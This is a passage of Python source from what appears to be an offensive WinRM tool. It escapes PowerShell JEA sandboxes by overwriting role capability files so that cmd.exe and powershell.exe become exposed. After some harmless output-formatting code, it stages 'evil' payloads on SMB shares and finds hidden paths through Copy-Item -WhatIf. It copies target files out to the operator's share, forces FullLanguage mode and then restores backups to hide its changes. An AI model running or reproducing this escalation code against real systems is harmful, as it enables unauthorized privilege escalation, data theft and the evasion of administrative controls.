    merged.update(extended)
    types = getattr(obj, "types", None) or []
    return types, merged


def _view_keys(
    types: typing.Optional[list], available: dict
) -> typing.Optional[list]:
    """
    Returns the curated default-view columns for an object's type, if known.
    The full canonical column set is returned (not just the columns present on
    this particular object) so that, e.g., files and directories -- which
    differ in whether they carry a Length -- still group into one aligned
    table with blanks where a value is missing, exactly like native PowerShell.
    Falls back to None (all properties) if the object carries none of them.
    """
    if not types:
        return None
    for needle, columns in _DEFAULT_VIEWS:
        if any(needle in t for t in types):
            if any(c in available for c in columns):
                return list(columns)
            return None
    return None


def _column_alignment(rows: list, key: str) -> str:
    """
    Returns 'r' (right) for a numeric or date/time column, else 'l' (left) --
    mirrors PowerShell's own Format-Table convention of right-aligning
    numbers and dates (both the data *and* the header), so a curated-view
    table (e.g. ls's Length/LastWriteTime) matches native PowerShell's look
    instead of the left-justified-everything style of a generic dump.
    """
    for row in rows:
        value = row.get(key)
        if _is_blank_value(value):
            continue
        if isinstance(value, bool):
            return "l"
        if isinstance(value, (int, float)):
            return "r"
        if isinstance(value, str) and _format_ps_datetime(value) is not None:
            return "r"
        return "l"
    return "l"


def _render_table(keys: list, rows: list, max_col: int = 48) -> str:
    """Renders a list of homogeneous objects as an aligned, PowerShell-like table."""

    def cell(value) -> str:
        text = _ps_display_value(value)
        text = text.replace("\r", "").replace("\n", " ")
        if len(text) > max_col:
            text = text[: max_col - 1] + "…"
        return text

    aligns = [_column_alignment(rows, k) for k in keys]
    matrix = [[cell(row.get(k)) for k in keys] for row in rows]
    widths = [len(str(k)) for k in keys]
    for row in matrix:
        for j, c in enumerate(row):
            widths[j] = max(widths[j], len(c))

    def pad(text: str, width: int, align: str) -> str:
        return text.rjust(width) if align == "r" else text.ljust(width)

    header = "  ".join(
        pad(str(k), widths[j], aligns[j]) for j, k in enumerate(keys)
    )
    sep = "  ".join("-" * widths[j] for j in range(len(keys)))
    out = [header, sep]
    out += [
        "  ".join(pad(c, widths[j], aligns[j]) for j, c in enumerate(row))
        for row in matrix
    ]
    return "\n".join(out)


def format_ps_output(items: list) -> str:
    """
    Formats a list of PSRP output objects client-side, without any remote
    formatting cmdlet. This is the *fallback* path, used only when a JEA
    endpoint hides Out-String (when Out-String is visible we render through it
    remotely for exact native formatting). Consecutive complex objects of the
    same shape are grouped into an aligned table -- using the type's curated
    default columns when known (see _DEFAULT_VIEWS) so a `ls`/`ps` shows a few
    meaningful columns instead of every property; primitives print one per line.
    """
    out = []
    i = 0
    n = len(items)
    while i < n:
        types, props = _display_props(items[i])
        if props is None:
            text = render_ps_object(items[i])
            if text:
                out.append(text)
            i += 1
            continue
        view = _view_keys(types, props)
        keys = view or list(props.keys())
        rows = []
        while i < n:
            t2, p2 = _display_props(items[i])
            if p2 is None:
                break
            k2 = _view_keys(t2, p2) or list(p2.keys())
            if k2 != keys:
                break
            rows.append(p2)
            i += 1
        if len(rows) == 1 and view is None:
            # An unknown single object reads better as a key/value list than a
            # 1-row table; known types keep their column headers.
            pairs = [
                f"{k}={_ps_display_value(v)}"
                for k, v in rows[0].items()
                if not _is_blank_value(v)
            ]
            out.append("  ".join(pairs))
        else:
            out.append(_render_table(keys, rows))
    # A properly-formatted table/list from this renderer should never contain
    # a genuinely blank interior line; strip any that show up (e.g. from a
    # stray empty string PSRP handed back mid-stream) so nothing but real
    # content -- header, separator, rows -- reaches the terminal, matching
    # runjail's clean native look instead of leaving gaps.
    lines = [line for line in "\n".join(out).split("\n") if line.strip() != ""]
    return "\n".join(lines)


# --- Universal Copy-Item escalation: rewrite the JEA config, then reconnect -----
# The one escape needing NO whitelisted exe / spawn cmdlet / reboot / callback:
# JEA RE-READS a role's capability (.psrc) file on EVERY new session, so an admin
# run-as that can write that file adds a shell to VisibleExternalCommands (and
# exposes every cmdlet), then just RECONNECTS to land in a session that now has a
# spawn primitive -> runjail/unrestrict work, even from an endpoint that exposed
# ONLY Copy-Item. LanguageMode lives in the .pssc (plugin-cached, not re-read live)
# so we don't depend on changing it -- exposing cmd.exe/powershell.exe is enough
# (external commands aren't language-gated). Paths/live-reread are deployment-
# specific -> VALIDATE ON THE LAB; discovery is auto -> known-defaults -> operator.

_JEA_SHELLS_PSRC = ("'C:\\Windows\\System32\\cmd.exe', "
                    "'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'")


def build_jailbreak_role_psrc() -> str:
    """A permissive RoleCapability (.psrc): every cmdlet/function/provider visible
    plus cmd.exe/powershell.exe as VisibleExternalCommands, so the next session has
    `externalcmd` (which escapes even NoLanguage). This is the file we drop over the
    endpoint's own role config."""
    return (
        "@{\n"
        "    GUID = '" + str(uuid.uuid4()) + "'\n"
        "    Author = 'dwr'\n"
        "    VisibleCmdlets = '*'\n"
        "    VisibleFunctions = '*'\n"
        "    VisibleProviders = '*'\n"
        "    VisibleExternalCommands = " + _JEA_SHELLS_PSRC + "\n"
        "}\n"
    )


def _psrc_make_permissive(original: str) -> str:
    """Turn a CAPTURED role .psrc into a permissive one, preserving its GUID so it
    stays the 'same' role file: VisibleCmdlets/Functions/Providers = '*' and
    cmd.exe/powershell.exe in VisibleExternalCommands. Falls back to a fresh
    generated .psrc when the original can't be parsed."""
    m = re.search(r"(?im)^\s*GUID\s*=\s*['\"]([0-9A-Fa-f-]{36})['\"]", original or "")
    guid = m.group(1) if m else str(uuid.uuid4())
    return (
        "@{\n"
        "    GUID = '" + guid + "'\n"
        "    Author = 'dwr'\n"
        "    VisibleCmdlets = '*'\n"
        "    VisibleFunctions = '*'\n"
        "    VisibleProviders = '*'\n"
        "    VisibleExternalCommands = " + _JEA_SHELLS_PSRC + "\n"
        "}\n"
    )


def _operator_ip_for(host: typing.Optional[str]) -> typing.Optional[str]:
    """The local IP the TARGET can reach us on: the source address of a socket
    routed toward `host` (UDP connect sends nothing). This is the IP to put in the
    \\\\<ip>\\share UNC. Returns None if it can't be determined."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect((host or "8.8.8.8", 445))
            return s.getsockname()[0]
        finally:
            s.close()
    except Exception:  # noqa: BLE001
        return None


class _CapturingHostUI(PSHostUserInterface):
    """A host UI that CAPTURES the server's host writes. Crucial for two things a
    JEA/NoLanguage session can't surface through streams: `Write-Host`, and the
    `-WhatIf`/ShouldProcess text (which travels as a host WriteLine, not a stream --
    verified: it lands in none of output/information/verbose). Everything else keeps
    the default no-op behaviour."""

    def __init__(self):
        super().__init__()
        self.captured: typing.List[str] = []

    def Write1(self, runspace, pipeline, value):
        self.captured.append(value)

    def Write2(self, runspace, pipeline, foreground_color, background_color, value):
        self.captured.append(value)

    def WriteLine1(self, runspace, pipeline):
        self.captured.append("\n")

    def WriteLine2(self, runspace, pipeline, value):
        self.captured.append(value + "\n")

    def WriteLine3(self, runspace, pipeline, foreground_color, background_color, value):
        self.captured.append(value + "\n")


def _make_capturing_host() -> PSHost:
    """A PSHost whose UI records host writes (Write-Host / -WhatIf), for the WhatIf
    .psrc search and to surface Write-Host in restricted sessions."""
    return PSHost(None, None, False, "devil-winrm", None, _CapturingHostUI(), "1.0.0.0")


def _drain_host(r_pool: RunspacePool) -> str:
    """Return + clear the host writes (Write-Host/WhatIf) captured on this pool's
    host since the last drain, or '' (no capturing host / nothing written)."""
    ui_obj = getattr(getattr(r_pool, "host", None), "ui", None)
    cap = getattr(ui_obj, "captured", None)
    if not cap:
        return ""
    text = "".join(cap)
    cap.clear()
    return text


def _parse_structured_command(command: str) -> typing.Optional[tuple]:
    """
    Parse a single `<Cmdlet> [-Param value | -Switch | positional] ...` line into
    (cmdlet, args, params) for a **structured** add_cmdlet invoke -- the ONLY way to
    run a command in a NoLanguage JEA session (add_script is rejected there). Returns
    None if it isn't a lone command (a pipeline / operator / variable / subexpression
    can't run structured anyway), so the caller can say so instead of failing opaquely.
    """
    if not command.strip():
        return None
    if any(ch in command for ch in ("|", ";", "$", "`", "&", "{", "}", ">", "<", "(", ")")):
        return None
    toks = quoted_command_split(command)
    if not toks or toks[0].startswith("-"):
        return None
    cmdlet, args, params = toks[0], [], {}
    i = 1
    while i < len(toks):
        t = toks[i]
        if len(t) > 1 and t[0] == "-" and not (t[1].isdigit() or t[1] == "."):
            name = t[1:]
            if i + 1 < len(toks) and not toks[i + 1].startswith("-"):
                params[name] = unquote(toks[i + 1])
                i += 2
            else:  # bare -Switch (WhatIf/Force/Recurse/...) -> a $true switch
                params[name] = True
                i += 1
        else:
            args.append(unquote(t))
            i += 1
    return cmdlet, args, params


class _LocalPsrcShare:
    """A short-lived local SMB share the JEA target pulls the .psrc from -- OS-
    adaptive: New-SmbShare on a Windows operator (reuses the running SMB service, so
    no 445 bind), impacket's SimpleSMBServer on Linux/macOS (anonymous). put()/get()
    move files through the backing temp dir. The target's JEA run-as reaches it as
    the MACHINE account / guest, so guest read must be allowed -- best-effort and
    reported clearly; the caller degrades to Set-Content / a manual source on failure.
    """

    def __init__(self, op_ip: str):
        self.op_ip = op_ip
        # UPPERCASE: impacket's SimpleSMBServer stores shares upper-cased and looks
        # them up case-SENSITIVELY (configparser.has_section), so a mixed-case UNC
        # fails to resolve -> the target sees "path does not exist". Windows'
        # New-SmbShare is case-insensitive, so uppercase is safe there too.
        self.name = ("DWR" + _rand_token()[:6]).upper()
        self.dir = tempfile.mkdtemp(prefix="dwr_share_")
        self.unc = None
        self._server = None
        self._is_windows = platform.system().lower().startswith("win")

    def put(self, filename: str, content: str) -> str:
        with open(os.path.join(self.dir, filename), "w",
                  encoding="ascii", newline="\r\n") as f:
            f.write(content)
        return self.unc + "\\" + filename

    def get(self, filename: str) -> typing.Optional[str]:
        try:
            with open(os.path.join(self.dir, filename), "r",
                      encoding="utf-8-sig", errors="replace") as f:
                return f.read()
        except OSError:
            return None

    def open(self) -> "_LocalPsrcShare":
        if not self.op_ip:
            raise RuntimeError("could not determine a local IP the target can reach")
        if self._is_windows:
            # Share ACL Everyone + NTFS grant Everyone (well-known SID S-1-1-0, locale-
            # independent) so the target's virtual run-as (machine account / guest)
            # can actually READ the file -- without the NTFS grant it sees the share
            # but "cannot find" the file (the temp dir's ACL is owner-only).
            ps = ("New-SmbShare -Name '{0}' -Path '{1}' -FullAccess 'Everyone' "
                  "-ErrorAction Stop | Out-Null; "
                  "icacls '{1}' /grant '*S-1-1-0:(OI)(CI)RX' | Out-Null").format(
                      self.name, self.dir)
            r = subprocess.run(["powershell", "-NoProfile", "-NonInteractive", "-Command", ps],
                               capture_output=True, text=True)
            if r.returncode != 0:
                raise RuntimeError("New-SmbShare failed (local admin required?): "
                                   + (r.stderr or r.stdout).strip()[:160])
        else:
            try:
                from impacket.smbserver import SimpleSMBServer
            except ImportError:
                raise RuntimeError("impacket not installed (pip install impacket)")
            try:
                # SMBSERVER binds the socket in the constructor, so a privilege/
                # in-use failure surfaces HERE (not silently in the serve thread).
                srv = SimpleSMBServer(listenAddress="0.0.0.0", listenPort=445)
            except PermissionError:
                raise RuntimeError("binding SMB port 445 needs root (run devil-winrm "
                                   "with sudo on Linux)")
            except OSError as e:
                raise RuntimeError("could not bind SMB port 445: {}".format(e))
            # Anonymous, SMB2/3, share name UPPER-cased (impacket looks it up case-
            # sensitively) -- mirrors the working `impacket-smbserver ... -smb2support`.
            srv.addShare(self.name, self.dir, "")
            srv.setSMB2Support(True)
            srv.setSMBChallenge("")
            self._server = srv
            threading.Thread(target=srv.start, daemon=True).start()
            time.sleep(0.6)  # let serve_forever start accepting before the target connects
        self.unc = "\\\\{}\\{}".format(self.op_ip, self.name)
        return self

    def close(self) -> None:
        try:
            if self._is_windows:
                subprocess.run(["powershell", "-NoProfile", "-NonInteractive", "-Command",
                                "Remove-SmbShare -Name '{}' -Force -ErrorAction "
                                "SilentlyContinue".format(self.name)],
                               capture_output=True, text=True)
            elif self._server is not None:
                try:
                    self._server.stop()   # not in every impacket version; thread is daemon
                except Exception:  # noqa: BLE001
                    pass
        finally:
            shutil.rmtree(self.dir, ignore_errors=True)


def _share_selftest(
    r_pool: RunspacePool, share: "_LocalPsrcShare"
) -> typing.Tuple[bool, str]:
    """PRE-FLIGHT: verify the TARGET can actually reach+read our share before we
    rely on it -- drop a probe file, have the target Copy-Item it to its temp. This
    turns the opaque mid-run failure into an upfront, clear diagnosis (reachability
    is fine per the operator; a failure here is the SMB SESSION being refused --
    guest-logon policy / signing on the target). Returns (ok, error)."""
    share.put("dwrprobe.txt", "ok\r\n")
    dst = "C:\\Windows\\Temp\\dwrprobe_" + _rand_token()[:6] + ".txt"
    return _copy_item_struct(r_pool, share.unc + "\\dwrprobe.txt", dst)


def _exfil_via_share(
    r_pool: RunspacePool, share: "_LocalPsrcShare", remote_path: str
) -> str:
    """Copy `remote_path` off the target INTO our share (which also CONFIRMS the
    path exists -- discovery), then read it back. Returns the text, or ''."""
    name = "orig_" + _rand_token()[:6]
    ok, _ = _copy_item_struct(r_pool, remote_path, share.unc + "\\" + name)
    return (share.get(name) or "") if ok else ""


def _apply_config_overwrite(
    r_pool: RunspacePool, target: str, unc: typing.Optional[str],
    content: str, can_write: bool,
) -> typing.Tuple[bool, str]:
    """Back up `target` to <target>.dwrbak, then overwrite it -- from `unc`
    (Copy-Item, works when only Copy-Item is visible) or, if no share, by writing
    `content` directly (Set-Content). Returns (ok, err)."""
    _copy_item_struct(r_pool, target, target + ".dwrbak")  # best-effort backup
    if unc:
        return _copy_item_struct(r_pool, unc, target)
    if can_write:
        return _write_text_struct(r_pool, target, content)
    return False, "no share and no write cmdlet available"


def _restore_configs(
    pool: RunspacePool, targets: list, staged: typing.Optional[str] = None
) -> None:
    """Post-escalation cleanup, in the now-escalated (full-cmdlet) session: restore
    each rewritten config from its `.dwrbak`, remove the backups, and delete the staged
    payload. The LIVE escalated session is unaffected -- a JEA role is only read at
    session creation -- so this just leaves the box as we found it. Best-effort."""
    restored = 0
    for tgt in targets:
        bak = tgt + ".dwrbak"
        ok, _ = _copy_item_struct(pool, bak, tgt)   # original back over our permissive one
        if ok:
            _remove_paths(pool, [bak])
            restored += 1
    if staged:
        _remove_paths(pool, [staged])
    if restored or staged:
        ui.line("info", "Cleaned up -- role config restored, backup + payload removed.")


def _jea_role_psrc_default_globs() -> list:
    """Standard on-disk locations of JEA role-capability files, for the blind
    'known-defaults' discovery pass (module RoleCapabilities folders, admin-writable)."""
    return [
        "C:\\Program Files\\WindowsPowerShell\\Modules\\*\\RoleCapabilities\\*.psrc",
        "C:\\Program Files\\WindowsPowerShell\\Modules\\*\\*\\RoleCapabilities\\*.psrc",
        "C:\\Program Files\\PowerShell\\Modules\\*\\RoleCapabilities\\*.psrc",
    ]


def _copy_item_struct(
    r_pool: RunspacePool, source: str, dest: str
) -> typing.Tuple[bool, str]:
    """Structured Copy-Item source->dest (NoLanguage-safe). Returns (ok, err)."""
    c = PowerShell(r_pool)
    (c.add_cmdlet("Copy-Item").add_parameter("LiteralPath", source)
       .add_parameter("Destination", dest).add_parameter("Force", True)
       .add_parameter("ErrorAction", "Stop"))
    try:
        c.invoke()
    except (WSManFaultError, WinRMTransportError) as e:
        return False, str(e)
    if c.had_errors:
        return False, "; ".join(str(e._to_string) for e in c.streams.error)
    return True, ""


def _write_text_struct(
    r_pool: RunspacePool, dest: str, text: str
) -> typing.Tuple[bool, str]:
    """Structured Set-Content dest=<text> (used when only a write cmdlet, not a
    UNC source, is available). Returns (ok, err)."""
    c = PowerShell(r_pool)
    (c.add_cmdlet("Set-Content").add_parameter("LiteralPath", dest)
       .add_parameter("Value", text).add_parameter("Force", True)
       .add_parameter("ErrorAction", "Stop"))
    try:
        c.invoke()
    except (WSManFaultError, WinRMTransportError) as e:
        return False, str(e)
    if c.had_errors:
        return False, "; ".join(str(e._to_string) for e in c.streams.error)
    return True, ""


def _discover_jea_config(r_pool: RunspacePool, cfg: str) -> dict:
    """
    AUTO discovery of the files backing this endpoint: {'pssc': <path|None>, 'psrc':
    [<role .psrc paths>]}. pssc via Get-PSSessionConfiguration.ConfigFilePath; psrc
    via the .pssc's RoleDefinitions role name(s) resolved under the module path.
    Best-effort -- empty in a locked role that hides Get-PSSessionConfiguration /
    Get-ChildItem (then the caller uses known defaults / an operator path). Never raises.
    """
    out = {"pssc": None, "psrc": []}
    try:
        safe_cfg = cfg.replace("'", "''")
        ps = PowerShell(r_pool)
        ps.add_script(
            "& { (Get-PSSessionConfiguration -Name '" + safe_cfg + "' -ErrorAction "
            "SilentlyContinue).ConfigFilePath }")
        ps.invoke()
        pssc = _obj_text(ps.output[0]).strip() if (not ps.had_errors and ps.output) else ""
    except Exception:  # noqa: BLE001
        pssc = ""
    if not pssc:
        return out
    out["pssc"] = pssc
    text = _read_one(r_pool, pssc, use_sb=True) or ""
    roles = re.findall(r"""RoleCapabilities\s*=\s*['"]([^'"]+)['"]""", text)
    for role in sorted(set(roles)):
        try:
            g = PowerShell(r_pool)
            g.add_script(
                "& { $env:PSModulePath -split ';' | ForEach-Object { "
                "Get-ChildItem -Path (Join-Path $_ '*\\RoleCapabilities\\" + role +
                ".psrc') -ErrorAction SilentlyContinue } | "
                "ForEach-Object { $_.FullName } }")
            g.invoke()
            for o in (g.output or []):
                t = _obj_text(o).strip()
                if t and t not in out["psrc"]:
                    out["psrc"].append(t)
        except Exception:  # noqa: BLE001
            pass
    return out


def discover_jea_role_configs(r_pool: RunspacePool, cfg: str) -> list:
    """[compat] the role .psrc paths only (see _discover_jea_config)."""
    return _discover_jea_config(r_pool, cfg)["psrc"]


def _resolve_default_role_psrcs(r_pool: RunspacePool) -> list:
    """Known-defaults discovery pass: expand the standard RoleCapabilities globs
    (needs Get-ChildItem visible). Returns absolute .psrc paths, or []."""
    paths = []
    try:
        g = PowerShell(r_pool)
        globs = ",".join("'" + p + "'" for p in _jea_role_psrc_default_globs())
        g.add_script("& { Get-ChildItem -Path " + globs + " -ErrorAction SilentlyContinue | "
                     "ForEach-Object { $_.FullName } }")
        g.invoke()
        for o in (g.output or []):
            t = _obj_text(o).strip()
            if t and t not in paths:
                paths.append(t)
    except Exception:  # noqa: BLE001
        pass
    return paths


def _whatif_role_patterns() -> list:
    """TARGETED wildcard paths where JEA role-capability (.psrc) files actually live
    -- searched FIRST (fast) before any broad scan. Covers the standard + versioned
    module RoleCapabilities dirs under both PS 5.1 and 7, and Program Files (x86)."""
    pats = []
    for root in ("C:\\Program Files\\WindowsPowerShell\\Modules",
                 "C:\\Program Files (x86)\\WindowsPowerShell\\Modules",
                 "C:\\Program Files\\PowerShell\\*\\Modules",
                 "C:\\Program Files\\PowerShell\\Modules"):
        pats.append(root + "\\*\\RoleCapabilities\\*.psrc")        # <Module>\RoleCapabilities
        pats.append(root + "\\*\\*\\RoleCapabilities\\*.psrc")     # <Module>\<version>\RoleCapabilities
    return pats


_WHATIF_DEST = "C:\\Windows\\Temp"


def _whatif_capture(r_pool: RunspacePool, cfg: str, patterns: list) -> str:
    """
    Run `Copy-Item -Path <pattern> -Destination <temp> -WhatIf` for each pattern
    through a pool with a CAPTURING host, and return the captured host text. -WhatIf
    RESOLVES each wildcard and reports the matched SOURCE path via a host WriteLine
    WITHOUT copying -- the ONLY way to enumerate files when Get-ChildItem is hidden.
    Never raises.
    """
    conn = getattr(r_pool, "connection", None)
    if conn is None:
        return ""
    host = _make_capturing_host()
    pool = None
    try:
        pool = RunspacePool(conn, host=host, configuration_name=cfg)
        pool.open()
        for pattern in patterns:
            try:
                ps = PowerShell(pool)
                (ps.add_cmdlet("Copy-Item").add_parameter("Path", pattern)
                   .add_parameter("Destination", _WHATIF_DEST).add_parameter("WhatIf", True)
                   .add_parameter("ErrorAction", "SilentlyContinue"))
                ps.invoke()
            except Exception:  # noqa: BLE001
                pass
    except Exception as e:  # noqa: BLE001
        log.info("whatif capture failed: %r", e)
    cap = "".join(getattr(getattr(host, "ui", None), "captured", []) or [])
    if pool is not None:
        try:
            pool.close()
        except Exception:  # noqa: BLE001
            pass
    return cap


def _parse_whatif_paths(text: str, suffix: str = ".psrc") -> list:
    """Pull SOURCE paths ending in `suffix` out of captured Copy-Item -WhatIf host
    text, locale-independently (read the paths, not the localized wording), dropping
    the C:\\Windows\\Temp destination copies."""
    found = []
    esc = re.escape(suffix)
    for m in re.finditer(r"[A-Za-z]:\\[^\r\n\"'«»]*?" + esc, text or ""):
        p = m.group(0).strip()
        if p and not p.lower().startswith(_WHATIF_DEST.lower()) and p not in found:
            found.append(p)
    return found


def _whatif_find_psrc(r_pool: RunspacePool, cfg: str, deep: bool = True) -> list:
    """Locate the endpoint's role .psrc with only Copy-Item: search the standard
    RoleCapabilities dirs FIRST (fast), then a broad `C:\\*..\\*.psrc` scan (slow, for
    a non-standard module path). Prefers role-capability files."""
    cap = _whatif_capture(r_pool, cfg, _whatif_role_patterns())
    found = _parse_whatif_paths(cap, ".psrc")
    if not found and deep:
        cap = _whatif_capture(r_pool, cfg, ["C:\\" + ("*\\" * d) + "*.psrc" for d in range(0, 9)])
        found = _parse_whatif_paths(cap, ".psrc")
    roles = [p for p in found if "\\rolecapabilities\\" in p.lower()]
    return roles or found


def _whatif_find_leaf(
    r_pool: RunspacePool, cfg: str, suffix: str, max_depth: int = 12
) -> typing.Optional[str]:
    """
    Find the LOCAL path of a file we just wrote to a share, with only Copy-Item
    -WhatIf -- exactly the manual recursive technique: probe each drive at increasing
    wildcard depth (`<drive>\\*..\\<suffix>`) until it resolves. `suffix` is the KNOWN
    share-relative path (e.g. `mary\\evil_ab.psrc`), so the match is precise. Shallow
    depths first (fast), early-exit on the first hit; searches C:/D:/E:. Returns the
    local path or None.
    """
    for drive in ("C:", "D:", "E:"):
        for lo, hi in ((0, 6), (6, max_depth + 1)):   # shallow first, then deep
            pats = [drive + "\\" + ("*\\" * d) + suffix for d in range(lo, hi)]
            hits = _parse_whatif_paths(_whatif_capture(r_pool, cfg, pats), suffix)
            if hits:
                return hits[0]
    return None


def _split_user(u: typing.Optional[str]) -> typing.Tuple[str, str]:
    """(domain, user) from 'DOMAIN\\user', 'user@domain', or bare 'user'."""
    u = u or ""
    if "\\" in u:
        d, n = u.split("\\", 1)
        return d, n
    if "@" in u:
        n, d = u.split("@", 1)
        return d, n
    return "", u


def _list_share_names(conn) -> list:
    """Share names to try writing to, from an impacket SMBConnection. Skips ONLY the
    named-pipe share IPC$ (not a filesystem) -- keeps EVERYTHING else including C$ /
    ADMIN$ / `home$` and other `$`-hidden shares, since a misconfig can leave any of
    them writable (and a hidden home share is exactly where our account can write)."""
    names = []
    try:
        for sh in conn.listShares():
            try:
                n = str(sh["shi1_netname"]).rstrip("\x00")
            except Exception:  # noqa: BLE001
                continue
            if n and n.upper() != "IPC$":
                names.append(n)
    except Exception:  # noqa: BLE001
        pass
    return names


def _list_subdirs(conn, share: str, rel_dir: str) -> list:
    """Sub-directory rel-paths of `rel_dir` in `share` (best-effort, [] on error)."""
    subs = []
    try:
        listing = conn.listPath(share, (rel_dir + "\\*") if rel_dir else "*")
    except Exception:  # noqa: BLE001
        return subs
    for f in listing:
        try:
            nm = f.get_longname()
        except Exception:  # noqa: BLE001
            continue
        if getattr(f, "is_directory", lambda: False)() and nm not in (".", ".."):
            subs.append((rel_dir + "\\" + nm) if rel_dir else nm)
    return subs


def _authed_share_write(
    host: str, user: str, password: typing.Optional[str], leaf: str, content: str,
    max_dirs: int = 120, max_depth: int = 4,
) -> typing.Tuple[typing.Optional[str], str]:
    """
    Write `content` as `leaf` into ANY directory the CONNECTING creds can write to --
    AUTHENTICATED (we're a CLIENT of the target's REAL SMB server, which accepts us
    non-guest, WITH signing), so it's NOT blocked by the target's "no unauthenticated
    guest" policy (unlike a share WE host). WALKS each non-admin share's directory tree
    (BFS, bounded, writable-looking dirs first) and drops the file in the first spot
    that accepts a write -- no hard-coded paths. Returns (UNC_written_or_None, detail).
    Needs impacket (operator side); the JEA Copy-Item then reads the file LOCALLY.
    """
    if not (host and user):
        return None, "no host/creds"
    try:
        from impacket.smbconnection import SMBConnection
    except ImportError:
        return None, "impacket not installed on the operator (pip install impacket)"
    dom, usr = _split_user(user)
    try:
        conn = SMBConnection(host, host)
        conn.login(usr, password or "", dom)
    except Exception as e:  # noqa: BLE001
        return None, "SMB login failed: {}".format(str(e).strip()[:140])
    # Directories to try in EVERY share even when we CAN'T LIST it: a home share
    # typically DENIES listing the root (ACCESS_DENIED on `\*`) but allows direct
    # access to `\<user>\` -- so we must try that (and other common writable dirs)
    # blindly, not only what enumeration reveals. (operator insight)
    always = [""]
    if usr:
        always += [usr, "Users\\" + usr, "home\\" + usr, "profiles\\" + usr, "users\\" + usr]
    always += ["Users\\Public", "public", "shared", "temp", "incoming", "upload",
               "Windows\\Temp"]
    hot = ("public", "temp", "incoming", "upload", "shared", "profiles", usr.lower())
    try:
        names = _list_share_names(conn)
        walked, last_err = 0, ""
        for share in names:
            queue = list(dict.fromkeys(always))   # ordered dedup, always-try first
            seen = set(queue)
            while queue and walked < max_dirs:
                rel_dir = queue.pop(0)
                walked += 1
                rel = (rel_dir + "\\" + leaf) if rel_dir else leaf
                try:
                    conn.putFile(share, rel, io.BytesIO(content.encode("ascii", "replace")).read)
                    return "\\\\{}\\{}\\{}".format(host, share, rel), ""
                except Exception as e:  # noqa: BLE001
                    last_err = str(e).strip()[:90]
                    log.info("putFile \\\\%s\\%s\\%s: %r", host, share, rel, e)
                depth = rel_dir.count("\\") + (1 if rel_dir else 0)
                if depth < max_depth:                       # enumerate deeper (may be denied)
                    subs = [s for s in _list_subdirs(conn, share, rel_dir) if s not in seen]
                    subs.sort(key=lambda p: 0 if any(h in p.lower() for h in hot) else 1)
                    for s in subs:
                        seen.add(s)
                        queue.append(s)
        return None, "no writable dir in {} share(s) [{}] ({} tried; last: {})".format(
            len(names), ", ".join(names[:6]) or "none", walked, last_err or "-")
    finally:
        try:
            conn.close()
        except Exception:  # noqa: BLE001
            pass


def _deliver_authed(
    r_pool: RunspacePool, cfg: str, host: typing.Optional[str],
    user: typing.Optional[str], password: typing.Optional[str], content: str,
) -> typing.Optional[str]:
    """Reliable delivery that sidesteps the target's guest-SMB block: write the .psrc
    to a share OUR creds can write (authenticated), then find its LOCAL path on the
    target (WhatIf) so the JEA Copy-Item reads it locally. Returns that local path, or
    None. Verbose about each step so a failure isn't silent."""
    if not user:
        return None
    ui.line("info", "Staging the payload to a writable share (authenticated as ",
            (user, "val.user"), ")...")
    leaf = "evil_" + _rand_token()[:8] + ".psrc"
    unc, err = _authed_share_write(host, user, password, leaf, content)
    if not unc:
        ui.warn("No writable share for this account -- {}.".format(err))
        return None
    ui.line("ok", "Staged at ", (unc, "val.path"), ".")
    # The KNOWN share-relative sub-path (e.g. 'mary\\evil_ab.psrc') -> a precise
    # suffix to Copy-Item -WhatIf-search for the local path.
    parts = unc.lstrip("\\").split("\\", 2)
    suffix = parts[2] if len(parts) > 2 else leaf
    ui.line("info", "Resolving its local path on the target (deep search, may take a moment)...")
    local = _whatif_find_leaf(r_pool, cfg, suffix)
    if local:
        ui.line("ok", "Local path: ", (local, "val.path"), ".")
        return local
    ui.warn("Staged the payload but couldn't resolve its local path. Point Copy-Item "
            "at it directly: unrestrict -m conf <local path> <role.psrc>")
    return None


def _open_fresh_pool(
    r_pool: RunspacePool, cfg: str, tries: int = 1, delay: float = 2.0
) -> typing.Optional[RunspacePool]:
    """Open a NEW RunspacePool on the same transport + configuration -- a fresh JEA
    session that re-reads the (now-rewritten) role .psrc. `tries`/`delay` retry while
    WinRM is bouncing (after Set-PSSessionConfiguration). Returns it, or None."""
    conn = getattr(r_pool, "connection", None)
    if conn is None:
        return None
    for attempt in range(max(1, tries)):
        try:
            rp = RunspacePool(conn, configuration_name=cfg)
            rp.open()
            return rp
        except Exception as e:  # noqa: BLE001
            log.info("fresh pool open failed (try %d): %r", attempt + 1, e)
            if attempt + 1 < tries:
                time.sleep(delay)
    return None


def _fulllanguage_flip_script(cfg: str) -> str:
    """
    Self-contained PowerShell that flips endpoint `cfg` to FullLanguage: resolve
    its .pssc via Get-PSSessionConfiguration, back it up to .dwrbak (once, so a
    repeat attempt never clobbers the true original), replace an existing
    LanguageMode line (single OR double quoted -- authoring style varies) or, if
    the .pssc relies on SessionType's implicit default and has no LanguageMode
    line at all, INSERT one right after the opening `@{` of the top-level
    hashtable (only the FIRST `@{` -- a nested one, e.g. inside RoleDefinitions,
    must not get a stray top-level key), then Set-PSSessionConfiguration -Force
    (restarts WinRM).

    Wrapped in `& { }` so Get-/Set-PSSessionConfiguration resolve even when the
    JEA role doesn't list them in VisibleCmdlets (still callable from inside a
    scriptblock -- the same visibility bypass the `funcwrap` technique uses).
    This is what makes the flip technique-agnostic: run it via ANY spawn
    primitive (a fresh child process, entirely outside the JEA proxy) and it
    works regardless of what that specific JEA role exposes. Success is verified
    by reconnecting afterward (see `_flip_and_reconnect`), not by this script's
    output, so every step is try/catch'd and failures are silent.
    """
    safe_cfg = cfg.replace("'", "''")
    pattern = r"""(?im)^(\s*LanguageMode\s*=\s*)['"][^'"]*['"]""".replace("'", "''")
    replacement = "$1'FullLanguage'".replace("'", "''")
    insert_missing = (
        r"""([regex]'@\{').Replace($c, "@{`r`n    LanguageMode = 'FullLanguage'", 1)"""
    )
    return (
        "& { try {"
        "$p = (Get-PSSessionConfiguration -Name '" + safe_cfg + "').ConfigFilePath;"
        "if ($p -and (Test-Path -LiteralPath $p)) {"
        "$bak = $p + '.dwrbak';"
        "if (-not (Test-Path -LiteralPath $bak)) { Copy-Item -LiteralPath $p -Destination $bak -Force };"
        "$c = Get-Content -LiteralPath $p -Raw;"
        "if ($c -match '" + pattern + "') {"
        "$c = $c -replace '" + pattern + "', '" + replacement + "'"
        "} else {"
        "$c = " + insert_missing +
        "};"
